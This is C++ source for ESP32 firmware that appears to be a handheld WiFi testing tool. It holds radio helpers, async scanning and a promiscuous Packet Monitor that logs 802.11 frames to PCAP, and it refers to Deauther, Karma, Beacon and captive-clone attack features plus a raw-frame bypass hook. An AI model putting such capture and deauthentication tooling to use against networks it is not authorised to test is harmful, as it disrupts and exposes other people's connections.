#include <esp_netif.h>
#include "KeyboardUI.h"
#include "SettingsStore.h"
#include "Touchscreen.h"
#include "config.h"
#include "esp_timer.h"
#include "esp_heap_caps.h"
#include "esp_wifi.h"
#include "esp_event.h" // reaudit 4: WPS raw scan-done event
#include "freertos/FreeRTOS.h"
#include "nvs_flash.h"
#include "freertos/queue.h"
#include "freertos/task.h"
#include "icon.h"
#include "shared.h"
#include "utils.h"
#include <HTTPClient.h> // Mark 1.30 GitHub OTA
#include <WiFiClientSecure.h>
#include "ota_config.h"
#include "mbedtls/sha256.h" // GitHub OTA asset digest verify
#include "mbedtls/platform.h" // OTA memory mode: PSRAM TLS alloc
void bleStackTeardown(); // bluetooth.cpp global, stop-only (no deinit)

extern "C" {
#include "lwip/etharp.h"
#include "lwip/netif.h"
}

/** Active-scan dwell per channel for STA scans (Arduino default 300 ms; shared.h WIFI_SCAN_ACTIVE_MS). */
static inline uint32_t wifiStaScanMsPerChannel() {
  return (uint32_t)constrain((long)WIFI_SCAN_ACTIVE_MS, 120L, 1500L);
}

/* Mark 1.34: shared header WiFi count. utils.cpp status bar reads it
 * via WifiScan::getLastCount(); there is no count variable in
 * shared.h, so this file-scope cache IS the shared header count.
 * Root cause of "header WiFi 0 forever": foreground WifiScan and
 * staWifiScanSync set bgHasResults/bgLastScanMs but never the count,
 * and getLastCount() additionally returned 0 whenever Auto Scan was
 * off or the last background scan was >90 s old. Now EVERY completed
 * STA scan (background, WifiScan, DeauthDetect, WPS, and the async
 * CaptiveClone/Hidden/Arp/FirmwareUpdate scans) publishes through
 * wifiPublishScanCount(), and the header shows the last known count
 * honestly until the next scan replaces it. */
static volatile int s_lastWifiCount = 0;
static volatile bool bgHasResults = false;
static volatile uint32_t bgLastScanMs = 0;
static void wifiPublishScanCount(int n) {
  if (n < 0) return; // failed/aborted scan: keep last known count
  s_lastWifiCount = n;
  bgHasResults = true;
  bgLastScanMs = millis();
}

namespace Deauther {
  extern void wsl_bypasser_send_raw_frame(const uint8_t *frame_buffer, int size);
}

// Mark 1.30 audit: Beacon/Deauther/Probe/WiFiScan leaked AP mode +
// promiscuous + hidden AP beaconing after exit. Idempotent reset.
static void wifiPromiscuousFilterRestoreAll(); // fwd (defined below)
static void wifiAsyncScanClearState(); // fwd (reaudit 6)
static void wifiBgBandRestore();       // fwd (reaudit 52)
static void wifiRadioResetForMenu() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  wifiPromiscuousFilterRestoreAll(); // Mark 1.33 Karma MGMT-only filter must not leak
  (void)esp_wifi_scan_stop();
  wifiAsyncScanClearState(); // reaudit 6: no stale active/owner into next feature
  wifiBgBandRestore();       // reaudit 52: never leave radio 2.4-only
  WiFi.scanDelete();
  WiFi.softAPdisconnect(true);
  WiFi.disconnect(true, false);
  WiFi.mode(WIFI_OFF);
}

/* Mark 1.31: one serial line per WiFi feature setup/exit so a
 * restart report can be matched to the exact feature + radio mode
 * + internal heap state at entry/exit. */
static void wifiFeatureLog(const char* name, const char* phase) {
  wifi_mode_t wm = WIFI_MODE_NULL;
  const esp_err_t gm = esp_wifi_get_mode(&wm);
  Serial.printf("[wifi] %s %s mode=%s freeInt=%u largestInt=%u\n", name, phase,
                gm == ESP_OK ? (wm == WIFI_MODE_AP ? "AP" : wm == WIFI_MODE_STA ? "STA" :
                                wm == WIFI_MODE_APSTA ? "APSTA" : "NULL") : "NOT_INIT",
                (unsigned)heap_caps_get_free_size(MALLOC_CAP_INTERNAL),
                (unsigned)heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL));
}
/* Mark 1.31 heap guard: entering a WiFi feature with a fragmented
 * internal heap is a restart suspect (driver alloc failure deep in
 * scan/AP setup). Refuse cleanly instead; log shows the numbers. */
static void wifiShowRadioError(const char* feature, const char* what); // fwd
static bool wifiHeapGuardOk(const char* name) {
  wifiFeatureLog(name, "setup");
  const size_t largest = heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL);
  wifi_mode_t wm = WIFI_MODE_NULL;
  const bool notInit = (esp_wifi_get_mode(&wm) == ESP_ERR_WIFI_NOT_INIT);
  // Mark 1.32 lesson: the 45k guard refused normal entry silently.
  // Reaudit 26: guard is real again but only at a critical floor
  // (driver init/scan allocs cannot succeed under ~10k contiguous),
  // and refusal is shown on screen, never silent.
  if (largest < 10000u) {
    Serial.printf("[wifi] %s CRITICAL internal heap largest=%u notInit=%d, refusing\n",
                  name, (unsigned)largest, (int)notInit);
    wifiShowRadioError(name, "low memory - restart");
    delay(900);
    return false;
  }
  if (largest < 45000u) {
    Serial.printf("[wifi] %s low internal heap largest=%u notInit=%d (entering anyway)\n",
                  name, (unsigned)largest, (int)notInit);
  }
  return true;
}

#ifdef TFT_BLACK
#undef TFT_BLACK
#endif
#define TFT_BLACK FEATURE_BG

#ifndef FEATURE_TEXT
#define FEATURE_TEXT ORANGE
#endif
#ifndef FEATURE_WHITE
#define FEATURE_WHITE 0xD7FB
#endif

#ifdef TFT_WHITE
#undef TFT_WHITE
#endif
#define TFT_WHITE FEATURE_TEXT

#ifdef WHITE
#undef WHITE
#endif
#define WHITE FEATURE_WHITE

#ifdef DARK_GRAY
#undef DARK_GRAY
#endif
#define DARK_GRAY UI_FG

static constexpr int kWifiScreenH = 320;
static constexpr int kWifiBodyTop = 37;

static int wifiContentBottom() {
  return featureHasTouchNavBar() ? touchNavContentBottomY() : kWifiScreenH;
}

static int wifiMaxLinesInZone(int contentTop, int lineHeight) {
  const int h = wifiContentBottom() - contentTop;
  if (h <= 0 || lineHeight <= 0) {
    return 1;
  }
  return h / lineHeight;
}

static void wifiClearBody(uint16_t color = TFT_BLACK) {
  const int bottom = wifiContentBottom();
  if (bottom > kWifiBodyTop) {
    tft.fillRect(0, kWifiBodyTop, tft.width(), bottom - kWifiBodyTop, color);
  }
}

static int wifiListBottomY() {
  return wifiContentBottom() - 4;
}

/* ---- Mark 1.33 shared WiFi radio helpers (audit items 12/16/18) ----
 * Every WiFi.mode()/softAP() result is checked with one retry; a
 * failure is shown on screen, never a silently dead radio and never
 * a silent refusal to enter (Mark 1.31 lesson). */
static void wifiPromiscuousFilterRestoreAll() {
  wifi_promiscuous_filter_t filt = {};
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_CTRL |
                     WIFI_PROMIS_FILTER_MASK_DATA | WIFI_PROMIS_FILTER_MASK_MISC;
  (void)esp_wifi_set_promiscuous_filter(&filt);
}

/* Reaudit 2: cap WiFi TX while boot caps are active (was the one
 * uncapped load). Pre-cap power is remembered once and restored by
 * wifiTxPowerRestore() as the last stagger stage. */
static int8_t s_txPowerBeforeCap = -1;
static bool s_txCapped = false;
static void wifiApplyTxCap() {
  const int8_t cap = powerCapTxPower();
  if (cap <= 0) return;
  int8_t cur = 0;
  if (esp_wifi_get_max_tx_power(&cur) != ESP_OK) return;
  if (!s_txCapped) s_txPowerBeforeCap = cur;
  if (cur > cap && esp_wifi_set_max_tx_power(cap) == ESP_OK) {
    s_txCapped = true;
    Serial.printf("[wifi] TX capped %d->%d (0.25dBm, boot caps)\n", cur, cap);
  }
}
void wifiTxPowerRestore() {
  if (!s_txCapped || s_txPowerBeforeCap <= 0) { s_txCapped = false; return; }
  wifi_mode_t wm = WIFI_MODE_NULL;
  if (esp_wifi_get_mode(&wm) == ESP_OK && wm != WIFI_MODE_NULL) {
    if (esp_wifi_set_max_tx_power(s_txPowerBeforeCap) == ESP_OK) {
      Serial.printf("[wifi] TX restored to %d (0.25dBm)\n", s_txPowerBeforeCap);
    }
  }
  s_txCapped = false; // next radio start after caps uses full power
}

/* Mark 1.34: C5 dual-band WiFi 6 STA profile, applied before every
 * STA scan/monitor start (never in the AP-start helpers, so
 * Deauther/Probe AP logic is untouched). Band AUTO = 2.4+5 GHz
 * (background scan was forced 2.4-only in 1.33, so 5 GHz networks
 * never reached the header count); protocols pinned to 802.11ax on
 * both bands (driver auto-adds b/g/n and a/n/ac below ax). TX:
 * capped while boot power caps are active (brownout-safe), restored
 * to the pre-cap driver default (full power) once caps lift --
 * never forced above the driver default. */
static void wifiApplyStaRadioProfile() {
#if defined(BOARD_NM_CYD_C5)
  wifi_mode_t wm = WIFI_MODE_NULL;
  if (esp_wifi_get_mode(&wm) == ESP_OK && wm != WIFI_MODE_NULL) {
    (void)esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
    wifi_protocols_t proto = {};
    proto.ghz_2g = WIFI_PROTOCOL_11AX;
    proto.ghz_5g = WIFI_PROTOCOL_11AX;
    (void)esp_wifi_set_protocols(WIFI_IF_STA, &proto);
  }
#endif
  if (powerCapTxPower() > 0) wifiApplyTxCap();
  else if (s_txCapped) wifiTxPowerRestore();
}

static bool wifiModeChecked(wifi_mode_t mode, const char* where) {
  if (WiFi.mode(mode)) { wifiApplyTxCap(); return true; }
  Serial.printf("[wifi] %s WiFi.mode(%d) failed, retrying\n", where, (int)mode);
  delay(120);
  if (WiFi.mode(mode)) { wifiApplyTxCap(); return true; }
  Serial.printf("[wifi] %s WiFi.mode(%d) failed twice\n", where, (int)mode);
  return false;
}

static bool wifiSoftApChecked(const char* ssid, const char* pass, int channel,
                              int hidden, int maxConn, const char* where) {
  if (channel < 1) channel = 1;
  if (WiFi.softAP(ssid, pass, channel, hidden, maxConn)) { wifiApplyTxCap(); return true; }
  Serial.printf("[wifi] %s softAP('%s' ch%d) failed, retrying\n", where, ssid, channel);
  WiFi.softAPdisconnect(true);
  delay(120);
  if (WiFi.softAP(ssid, pass, channel, hidden, maxConn)) { wifiApplyTxCap(); return true; }
  Serial.printf("[wifi] %s softAP('%s' ch%d) failed twice\n", where, ssid, channel);
  return false;
}
static bool wifiSoftApChecked(const String& ssid, const String& pass, int channel,
                              const char* where) {
  return wifiSoftApChecked(ssid.c_str(), pass.length() ? pass.c_str() : nullptr,
                           channel, 0, 4, where);
}

/* On-screen radio error (Matrix green chrome). Non-blocking: caller
 * decides whether to stay (Start failed) or exit cleanly (setup). */
/* Reaudit 25: error box is sticky for ~2.5 s. Callers used to
 * redraw the full screen right after showing it (Captive/Karma/
 * WiFiScan), erasing it before it could be read. wifiRadioErrorTick
 * (from updateStatusBar) repaints it until expiry; key call sites
 * were also reordered to draw first, error last. */
static char s_radioErrFeature[24] = {0};
static char s_radioErrWhat[40] = {0};
static uint32_t s_radioErrUntilMs = 0;
static uint32_t s_radioErrDrawnMs = 0;
static void wifiDrawRadioErrorBox() {
  const char* feature = s_radioErrFeature;
  const char* what = s_radioErrWhat;
  const int y = 150;
  tft.fillRect(8, y, tft.width() - 16, 44, FEATURE_BG);
  tft.drawRoundRect(8, y, tft.width() - 16, 44, 6, UI_WARN);
  tft.setTextFont(1);
  tft.setTextSize(1);
  tft.setTextColor(UI_WARN, FEATURE_BG);
  tft.setCursor(16, y + 8);
  tft.print(feature);
  tft.print(": radio failed");
  tft.setTextColor(UI_TEXT, FEATURE_BG);
  tft.setCursor(16, y + 24);
  tft.print(what);
  tft.print(" - tap Exit / retry");
}
static void wifiShowRadioError(const char* feature, const char* what) {
  soundPlay(SoundFx::Error);
  strncpy(s_radioErrFeature, feature ? feature : "", sizeof(s_radioErrFeature) - 1);
  s_radioErrFeature[sizeof(s_radioErrFeature) - 1] = '\0';
  strncpy(s_radioErrWhat, what ? what : "", sizeof(s_radioErrWhat) - 1);
  s_radioErrWhat[sizeof(s_radioErrWhat) - 1] = '\0';
  s_radioErrUntilMs = millis() + 2500;
  s_radioErrDrawnMs = millis();
  wifiDrawRadioErrorBox();
  Serial.printf("[wifi] %s radio error shown: %s\n", feature, what);
}
void wifiRadioErrorTick() {
  if (!s_radioErrUntilMs) return;
  const uint32_t now = millis();
  if ((int32_t)(now - s_radioErrUntilMs) >= 0) { s_radioErrUntilMs = 0; return; }
  if (now - s_radioErrDrawnMs >= 400) {
    s_radioErrDrawnMs = now;
    wifiDrawRadioErrorBox();
  }
}

/* Async STA scan state machine (audit 16/31): copy of the WifiScan /
 * DeauthDetect pattern. Begin returns immediately; the feature loop
 * polls, so Exit stays alive and the screen never freezes 6-11 s.
 * Poll: -2 = still running, >=0 = network count, -1 = failed.
 * Results stay in the driver until the caller copies them out. */
/* Reaudit 6: owner + generation. Before, any feature could poll/
 * abort another feature's scan, a stale active flag survived radio
 * reset (next Begin returned "already running" for a dead scan),
 * and a late result could be read by the wrong feature. Now Begin
 * claims ownership (preempting a stale different-owner scan),
 * Poll/Abort only act for the owner, and reset/exit clears state. */
static bool s_wifiAsyncScanActive = false;
static uint32_t s_wifiAsyncScanT0 = 0;
static int s_wifiAsyncScanResult = -1;
static const char* s_wifiAsyncScanOwner = nullptr;
static uint32_t s_wifiAsyncScanGen = 0;

static bool wifiAsyncOwnerEq(const char* a, const char* b) {
  if (a == b) return true;
  if (!a || !b) return false;
  return strcmp(a, b) == 0; // literal pooling is not guaranteed
}
static void wifiAsyncScanClearState() {
  s_wifiAsyncScanActive = false;
  s_wifiAsyncScanResult = -1;
  s_wifiAsyncScanOwner = nullptr;
  s_wifiAsyncScanGen++;
}

static bool wifiAsyncScanBegin(const char* owner, bool staMode = true) {
  if (s_wifiAsyncScanActive) {
    if (wifiAsyncOwnerEq(s_wifiAsyncScanOwner, owner)) return true; // ours, running
    // Stale scan from another feature: stop it, take ownership.
    Serial.printf("[wifi] async scan preempt %s -> %s\n",
                  s_wifiAsyncScanOwner ? s_wifiAsyncScanOwner : "?",
                  owner ? owner : "?");
    (void)esp_wifi_scan_stop();
    wifiAsyncScanClearState();
  }
  s_wifiAsyncScanOwner = owner;
  s_wifiAsyncScanGen++;
  pauseBackgroundRadioTasks();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  WiFi.scanDelete();
  if (staMode) {
    if (!wifiModeChecked(WIFI_STA, "asyncScan")) {
      wifiAsyncScanClearState();
      return false;
    }
    WiFi.disconnect();
    wifiApplyStaRadioProfile(); // Mark 1.34 dual-band ax before scan
    delay(40);
  }
  const uint32_t dwell = wifiStaScanMsPerChannel();
  int ret = WiFi.scanNetworks(true, true, false, dwell);
  for (int attempt = 0; ret == WIFI_SCAN_FAILED && attempt < 2; attempt++) {
    // Retry: a just-stopped bg/stale scan can reject the first start.
    WiFi.scanDelete();
    delay(80);
    ret = WiFi.scanNetworks(true, true, false, dwell);
  }
  if (ret == WIFI_SCAN_RUNNING) {
    s_wifiAsyncScanActive = true;
    s_wifiAsyncScanT0 = millis();
    s_wifiAsyncScanResult = -1;
    soundPlay(SoundFx::ScanStart);
    return true;
  }
  if (ret >= 0) { // finished synchronously (cache/fast path)
    s_wifiAsyncScanActive = false;
    s_wifiAsyncScanResult = ret;
    wifiPublishScanCount(ret); // Mark 1.34 header count
    return true;
  }
  wifiAsyncScanClearState();
  return false;
}

static int wifiAsyncScanPoll(const char* owner) {
  if (!wifiAsyncOwnerEq(s_wifiAsyncScanOwner, owner)) return -1; // not ours (stale)
  if (!s_wifiAsyncScanActive) return s_wifiAsyncScanResult;
  const int n = WiFi.scanComplete();
  if (n == WIFI_SCAN_RUNNING) {
    if (millis() - s_wifiAsyncScanT0 > 25000u) {
      (void)esp_wifi_scan_stop();
      wifiAsyncScanClearState();
      WiFi.scanDelete();
      Serial.println("[wifi] async scan timeout");
      return -1;
    }
    return -2;
  }
  s_wifiAsyncScanActive = false;
  s_wifiAsyncScanResult = n < 0 ? -1 : n;
  if (n >= 0) wifiPublishScanCount(n); // Mark 1.34 header count
  return s_wifiAsyncScanResult;
}

static void wifiAsyncScanAbort(const char* owner = nullptr) {
  if (owner && s_wifiAsyncScanOwner && !wifiAsyncOwnerEq(s_wifiAsyncScanOwner, owner)) return;
  if (s_wifiAsyncScanActive) {
    (void)esp_wifi_scan_stop();
  }
  wifiAsyncScanClearState();
  WiFi.scanDelete();
}

/* Mark 1.34: background scan is dual-band now (reaudit 52's
 * 2.4-only restriction removed -- 5 GHz networks never counted).
 * Band restore stays as a defensive AUTO reset on scan stop and
 * every radio reset, so no feature inherits a restricted band. */
static void wifiBgBandRestore() {
#if defined(BOARD_NM_CYD_C5)
  wifi_mode_t wm = WIFI_MODE_NULL;
  if (esp_wifi_get_mode(&wm) == ESP_OK && wm != WIFI_MODE_NULL) {
    (void)esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
  }
#endif
}

namespace PacketMonitor {

/** Toolbar / meter strip fills (0x4208); file-level DARK_GRAY is remapped to UI_FG for text. */
static constexpr uint16_t kPtmToolbarBg = 0x0120; // Mark 1.25 Matrix fg, was gray

static bool s_ptmHwReady = false;
static int s_ptmAppliedCh = -1; // Mark 1.31 was loop-static: stale across entries

#define MAX_CH 14
#define SNAP_LEN MORTALDIV_PCAP_SNAP_LEN

static constexpr uint32_t PCAP_MAGIC_USEC = 0xa1b2c3d4;
static constexpr uint16_t PCAP_VER_MAJOR = 2;
static constexpr uint16_t PCAP_VER_MINOR = 4;
static constexpr uint32_t PCAP_SNAPLEN   = 65535;
static constexpr uint32_t PCAP_DLT_IEEE802_11_RADIO = 127;

static constexpr uint16_t RADIOTAP_LEN = 19;
static constexpr uint32_t RADIOTAP_PRESENT =
  (1u << 1) |
  (1u << 3) |
  (1u << 5) |
  (1u << 11) |
  (1u << 19);

struct __attribute__((packed)) RadiotapHdr16 {
  uint8_t  it_version;
  uint8_t  it_pad;
  uint16_t it_len;
  uint32_t it_present;
  uint8_t  flags;
  uint8_t  pad2;
  uint16_t chan_freq;
  uint16_t chan_flags;
  int8_t   dbm_antsignal;
  uint8_t  antenna;
  uint8_t  mcs_known;
  uint8_t  mcs_flags;
  uint8_t  mcs;
};

struct __attribute__((packed)) PcapGlobalHeader {
  uint32_t magic_number;
  uint16_t version_major;
  uint16_t version_minor;
  int32_t  thiszone;
  uint32_t sigfigs;
  uint32_t snaplen;
  uint32_t network;
};

struct __attribute__((packed)) PcapRecordHeader {
  uint32_t ts_sec;
  uint32_t ts_usec;
  uint32_t incl_len;
  uint32_t orig_len;
};

static bool  pcapEnabled = false;
static bool  pcapMounted = false;
static File  pcapFile;
static String pcapPath;
static uint32_t pcapPacketsWritten = 0;
static uint32_t pcapDropped = 0;
static uint32_t pcapLastFlushMs = 0;

static constexpr uint8_t PCAP_POOL_SIZE = MORTALDIV_PCAP_POOL_SIZE;
struct PcapSlot {
  PcapRecordHeader hdr;
  uint16_t caplen;
  uint8_t  data[SNAP_LEN + RADIOTAP_LEN];
};
#if BOARD_HAS_ESP32S3
static PcapSlot pcapPoolStorage[PCAP_POOL_SIZE];
static PcapSlot* pcapPool = pcapPoolStorage;
#else
// Classic ESP32: keep ~1.6KB+ out of .bss; allocate only when PCAP logging starts.
static PcapSlot* pcapPool = nullptr;
#endif
static QueueHandle_t pcapFreeQ = nullptr;
static QueueHandle_t pcapWriteQ = nullptr;

static bool pcapMountSD() {
  if (pcapMounted) {
    if (SD.cardType() != CARD_NONE) return true;
    pcapMounted = false;
  }
  pcapMounted = isSDCardAvailable();
  return pcapMounted;
}

static bool pcapEnsureDir(const char* dirPath) {
  if (!pcapMountSD()) return false;
  if (SD.exists(dirPath)) return true;
  if (SD.mkdir(dirPath)) return true;
  if (dirPath && dirPath[0] == '/') return SD.mkdir(dirPath + 1);
  return false;
}

static bool pcapMakeNextPath(String& outPath) {

  for (uint16_t i = 0; i < 10000; i++) {
    char buf[64];
    snprintf(buf, sizeof(buf), "%s/ptm_%04u.pcap", CAPTURE_DIR, (unsigned)i);
    if (!SD.exists(buf)) { outPath = String(buf); return true; }
  }
  return false;
}

static void pcapDisableAndCloseFile() {
  pcapEnabled = false;

  if (pcapWriteQ && pcapFreeQ) {
    uint8_t slotIdx;
    while (xQueueReceive(pcapWriteQ, &slotIdx, 0) == pdTRUE) {
      xQueueSend(pcapFreeQ, &slotIdx, 0);
    }
  }

  if (pcapFile) {
    pcapFile.flush();
    pcapFile.close();
  }
  pcapPath = "";
}

static void pcapStop() {
  pcapDisableAndCloseFile();

  if (pcapWriteQ) { vQueueDelete(pcapWriteQ); pcapWriteQ = nullptr; }
  if (pcapFreeQ)  { vQueueDelete(pcapFreeQ);  pcapFreeQ  = nullptr; }
#if !BOARD_HAS_ESP32S3
  // Reaudit 24: pool (~23.6 KB on C5) was malloc'd once and never
  // freed. Callers stop promiscuous + delay before pcapStop (exit
  // paths) or call it at entry with radio down, and pcapEnabled is
  // already false, so no callback can be using a slot here.
  if (pcapPool) { free(pcapPool); pcapPool = nullptr; }
#endif

  pcapPacketsWritten = 0;
  pcapDropped = 0;
  pcapLastFlushMs = 0;
}

static void pcapStart() {

  pcapStop();

  if (!pcapEnsureDir(CAPTURE_DIR)) return;
  if (!pcapMakeNextPath(pcapPath)) return;

  pcapFile = SD.open(pcapPath.c_str(), FILE_WRITE);
  if (!pcapFile) { pcapPath = ""; return; }

  PcapGlobalHeader gh{};
  gh.magic_number = PCAP_MAGIC_USEC;
  gh.version_major = PCAP_VER_MAJOR;
  gh.version_minor = PCAP_VER_MINOR;
  gh.thiszone = 0;
  gh.sigfigs = 0;
  gh.snaplen = PCAP_SNAPLEN;
  gh.network = PCAP_DLT_IEEE802_11_RADIO;
  if (pcapFile.write((const uint8_t*)&gh, sizeof(gh)) != sizeof(gh)) {
    pcapFile.close();
    pcapPath = "";
    return;
  }

  pcapFreeQ = xQueueCreate(PCAP_POOL_SIZE, sizeof(uint8_t));
  pcapWriteQ = xQueueCreate(PCAP_POOL_SIZE, sizeof(uint8_t));
  if (!pcapFreeQ || !pcapWriteQ) {
    pcapStop();
    return;
  }

#if !BOARD_HAS_ESP32S3
  if (!pcapPool) {
    pcapPool = (PcapSlot*)malloc(sizeof(PcapSlot) * PCAP_POOL_SIZE);
    if (!pcapPool) {
      pcapStop();
      return;
    }
  }
#endif

  for (uint8_t i = 0; i < PCAP_POOL_SIZE; i++) {
    xQueueSend(pcapFreeQ, &i, 0);
  }

  pcapEnabled = true;
  pcapLastFlushMs = millis();
}

static void ptmEnsureNvs() {
  esp_err_t ret = nvs_flash_init();
  if (ret == ESP_ERR_NVS_NO_FREE_PAGES || ret == ESP_ERR_NVS_NEW_VERSION_FOUND) {
    ESP_ERROR_CHECK(nvs_flash_erase());
    ret = nvs_flash_init();
  }
  if (ret != ESP_OK && ret != ESP_ERR_INVALID_STATE) {
    ESP_ERROR_CHECK(ret);
  }
}

static bool ptmStartRadioAndPcapOnce() {
  // Mark 1.32: init via Arduino WiFi only. Raw esp_wifi_init bypassed
  // Arduino lowLevelInitDone and poisoned every later WiFi feature.
  // Reaudit 5: failure is returned and the feature exits, instead of
  // running a flat graph on a dead radio.
  ptmEnsureNvs();
  if (!wifiModeChecked(WIFI_STA, "PacketMonitor")) {
    wifiShowRadioError("Packet Monitor", "STA mode");
    return false;
  }
  WiFi.disconnect();
  wifiApplyStaRadioProfile(); // Mark 1.34 band AUTO: 5 GHz channels reachable
  wifiPromiscuousFilterRestoreAll(); // Mark 1.33 undo Karma MGMT-only filter
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  pcapStart();
  if (pcapEnabled && pcapPath.length()) {
    Serial.printf("[PCAP] PacketMonitor logging to SD: %s\n", pcapPath.c_str());
  } else {
    Serial.println("[PCAP] PacketMonitor: SD/PCAP logging not started (no SD or open failed).");
  }
  return true;
}

static uint16_t pcapChannelToFreqMHz(uint8_t channel) {
  if (channel == 14) return 2484;
  if (channel >= 1 && channel <= 13) return (uint16_t)(2407 + channel * 5);

  if (channel >= 32) return (uint16_t)(5000 + channel * 5);
  return 0;
}

static uint16_t pcapChannelFlags(uint16_t freqMHz) {

  if (freqMHz >= 2400 && freqMHz < 2500) return 0x0080;
  if (freqMHz >= 4900 && freqMHz < 6000) return 0x0100;
  return 0;
}

#define MAX_X MORTALDIV_PKT_GRAPH_WIDTH
#define MAX_Y 320

ArduinoFFT<float> FFT; // Mark 1.34: float FFT, upstream 256 samples below

bool btnLeftPressed = false;
bool btnRightPressed = false;

Preferences preferences;

/* Upstream-exact restore: the reference V2 build uses 256
 * samples (shared.h macro was cut to 128 in 1.33 for other graphs,
 * which halved this spectrum and changed its look). Local constant
 * so no other feature's FFT size changes. */
const uint16_t samples = 256;
const double samplingFrequency = 5000;

double attenuation = 10; // upstream AGC state, reset on entry

unsigned int sampling_period_us;
unsigned long microseconds;

float vReal[samples];
float vImag[samples];

byte palette_red[MORTALDIV_FFT_PALETTE_SIZE], palette_green[MORTALDIV_FFT_PALETTE_SIZE],
     palette_blue[MORTALDIV_FFT_PALETTE_SIZE];
static uint16_t palette_lut[128]; // Mark 1.33 precomputed RGB565 (audit 41)

bool buttonPressed = false;
bool buttonEnabled = true;
uint32_t lastDrawTime;
uint32_t lastButtonTime;
volatile uint32_t tmpPacketCounter; // reaudit 7: wifi-task writer, atomic exchange reader
static uint32_t s_ptmFramePkts = 0;
static float s_rateHist[samples] = {0};
static uint16_t s_ratePos = 0;
static int s_ptmLastY[samples >> 1] = {0};
static void ptmResetGraphHistory() { // reaudit 7: no stale spectrum across entries
  memset(s_rateHist, 0, sizeof(s_rateHist));
  memset(s_ptmLastY, 0, sizeof(s_ptmLastY));
  s_ratePos = 0;
  s_ptmFramePkts = 0;
}
uint32_t pkts[MAX_X];
volatile uint32_t deauths = 0; // Mark 1.34 wifi-task writer
unsigned int ch = 1;
volatile int rssiSum = 0;

unsigned int epoch = 0;
unsigned int color_cursor = 2016;

bool do_sampling_FFT() {
  /* Mortal DIV fix (Nabin hardware test): EXACT upstream
   * do_sampling_FFT (reference main branch, wifi.cpp),
   * ported faithfully. Previous build wrongly dropped the mirrored
   * left half (right-half-only waterfall/area), dropped mean/DC
   * removal, and fed a history buffer instead of upstream sampling.
   * Upstream, unchanged: 256 samples @5000Hz, vReal=tmpPacketCounter
   * *300 sampled over time, vImag=1, mean removal, Hamming FFT,
   * mirrored waterfall centered x=120 (full 240px), mirrored area
   * graph x=0..127 + x=120..247 h=50 y=38, heat palette, AGC
   * tattenuation=max_k/127 monotonic, Ch:/Packet: toolbar, delay(10).
   * Only adaptations: float FFT (same magnitudes), atomic counter
   * read (wifi task writer), palette LUT (identical RGB565), row
   * clipped at nav bar (upstream wifiContentBottom guard). */
  microseconds = micros();
  float mean = 0;
  for (int i = 0; i < samples; i++) {
    vReal[i] = (float)__atomic_load_n(&tmpPacketCounter, __ATOMIC_RELAXED) * 300.0f;
    vImag[i] = 1;
    mean += vReal[i]; // same accumulation order as the old second pass
    while (micros() - microseconds < sampling_period_us) { }
    microseconds += sampling_period_us;
  }
  mean /= samples;
  for (uint16_t i = 0; i < samples; i++) vReal[i] -= mean;
  microseconds = micros();
  FFT.windowing(vReal, samples, FFTWindow::Hamming, FFTDirection::Forward);
  FFT.compute(vReal, vImag, samples, FFTDirection::Forward);
  FFT.complexToMagnitude(vReal, vImag, samples);

  unsigned int left_x = 120;
  unsigned int graph_y_offset = 91;
  int max_k = 0;
  const int plotY = (int)epoch + (int)graph_y_offset;
  const bool plotVisible = plotY < wifiContentBottom();
  // Precompute each bin's clamped level once per frame. The old
  // code recomputed vReal/attenuation + clamp + map() three times
  // (waterfall + both area graphs); the values below are exactly
  // those computations, so every pixel is unchanged.
  static uint8_t s_k[samples >> 1];
  static int16_t s_areaY[samples >> 1];
  for (int j = 0; j < samples >> 1; j++) {
    int k = (int)(vReal[j] / attenuation);
    if (k > max_k) max_k = k;
    if (k < 0) k = 0;
    if (k > 127) k = 127;
    s_k[j] = (uint8_t)k;
    // == 50 - map(k, 0, 127, 0, 50) + 38, integer-identical
    s_areaY[j] = (int16_t)(50 - (k * 50) / 127 + 38);
  }
  // Mirrored waterfall row, batched pushColors (identical pixels).
  static uint16_t s_row[240];
  if (plotVisible) {
    memset(s_row, 0, sizeof(s_row)); // TFT_BLACK == 0
    for (int j = 0; j < samples >> 1; j++) {
      uint16_t color = palette_lut[s_k[j]];
      int vx = (int)left_x + j; if (vx < 240) s_row[vx] = color;
      int mx = (int)left_x - j; if (mx >= 0) s_row[mx] = color;
    }
    tft.setAddrWindow(0, plotY, 240, 1);
    tft.pushColors(s_row, 240);
  }

  unsigned int area_graph_x_offset = 120;
  unsigned int area_graph_height = 50;
  unsigned int area_graph_y_offset = 38;
  tft.fillRect(area_graph_x_offset, area_graph_y_offset, (samples >> 1),
               area_graph_height, TFT_BLACK);
  for (int j = 0; j < samples >> 1; j++) {
    unsigned int color = palette_lut[s_k[j]];
    int current_y = s_areaY[j];
    unsigned int x = area_graph_x_offset + j;
    if (j > 0 && x <= 240) {
      tft.fillTriangle(x - 1, area_graph_y_offset + area_graph_height, x,
                       area_graph_y_offset + area_graph_height, x - 1,
                       s_ptmLastY[j - 1], color);
      tft.fillTriangle(x - 1, s_ptmLastY[j - 1], x,
                       area_graph_y_offset + area_graph_height, x,
                       current_y, color);
    }
    s_ptmLastY[j] = current_y;
  }
  // Mirrored (flipped) area graph, upstream second half.
  unsigned int area_graph_width = (samples >> 1);
  int area_graph_x_offset_flipped = (int)left_x - (int)area_graph_width;
  if (area_graph_x_offset_flipped < 0) area_graph_x_offset_flipped = 0;
  tft.fillRect((unsigned)area_graph_x_offset_flipped, area_graph_y_offset,
               area_graph_width, area_graph_height, TFT_BLACK);
  for (int j = 0; j < samples >> 1; j++) {
    unsigned int color = palette_lut[s_k[j]];
    int current_y = s_areaY[j];
    unsigned int x = (unsigned)area_graph_x_offset_flipped + area_graph_width - j - 1;
    if (j > 0) {
      tft.fillTriangle(x + 1, area_graph_y_offset + area_graph_height, x,
                       area_graph_y_offset + area_graph_height, x + 1,
                       s_ptmLastY[j - 1], color);
      tft.fillTriangle(x + 1, s_ptmLastY[j - 1], x,
                       area_graph_y_offset + area_graph_height, x,
                       current_y, color);
    }
    s_ptmLastY[j] = current_y;
  }

